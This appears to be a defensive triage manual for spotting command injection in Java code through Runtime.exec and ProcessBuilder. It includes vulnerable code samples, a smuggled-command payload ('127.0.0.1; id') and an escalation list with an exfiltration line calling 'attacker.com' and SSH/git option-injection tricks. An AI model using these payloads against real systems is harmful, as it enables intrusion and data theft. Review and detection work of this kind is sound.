# Command Injection — Judgment Manual

## Trigger
`sinks-inventory.json` contains `command-injection` category: `Runtime.exec()`, `ProcessBuilder.start()`.

## Confirmation Checklist

1. **Command string or individual arg?** — `Runtime.exec("cmd " + input)` = command injection. `Runtime.exec(new String[]{"cmd", input})` = arg injection (lower severity, but can still be exploitable).
2. **Is input the command itself?** — If user controls the executable name (not just args), it's full RCE. Example: `Runtime.exec(input)`.
3. **Shell metacharacters reachable?** — `; | & $() `` \n` — if input reaches shell (`/bin/sh -c`), these enable command chaining.
4. **Is `ProcessBuilder` using List or String?** — `new ProcessBuilder("cmd", input)` → arg injection. `new ProcessBuilder("cmd " + input)` → command injection.
5. **Is this a @Tool/feature?** — Admin panel "execute shell" with `@Tool` annotation is a design feature, not a vulnerability. Skip.

## Code Pattern Recognition

### Vulnerable
```java
// Full command concatenation
Runtime.getRuntime().exec("ping -c 1 " + request.getParameter("host"));
// Payload: 127.0.0.1; id

// Shell mode with user input
Runtime.getRuntime().exec(new String[]{"/bin/sh", "-c", "ping " + host});

// ProcessBuilder with concatenated command
new ProcessBuilder("/bin/sh", "-c", "echo " + input).start();
```

### Safe / Feature (not a vuln)
```java
// Individual args via ProcessBuilder
new ProcessBuilder("ping", "-c", "1", host).start();  // Arg injection only

// Hardcoded command
Runtime.getRuntime().exec("systemctl restart tomcat");  // SAFE
```

## Shell Metacharacter Table

| Char | bash/sh | cmd.exe |
|------|---------|---------|
| `;` | Command separator | — |
| `\|` | Pipe | Pipe |
| `&` | Background | Command separator |
| `&&` | AND | AND |
| `\|\|` | OR | OR |
| `` `cmd` `` | Command substitution | — |
| `$(cmd)` | Command substitution | — |
| `\n` | Newline = new command | — |

## Exploitability Assessment

| Factor | High | Medium | Low |
|--------|------|--------|-----|
| Injection point | Command string | Individual arg | Highly sanitized arg |
| Shell access | `/bin/sh -c` wrapper | Direct exec | No shell |
| Executable controlled | User picks command | Fixed binary | Hardcoded path |
| Auth | No auth | User login | Admin/feature |

## Arg Injection → RCE Escalation

Even if only args are controllable, certain binaries enable RCE:
- `find / -name "x"; id` — inject extra command
- `curl $(whoami).attacker.com` — data exfiltration
- `git clone --config core.gitProxy=cmd` — config injection
- `ssh -o ProxyCommand=cmd` — SSH option injection

Flag arg injection as lower severity unless such escalation is possible.
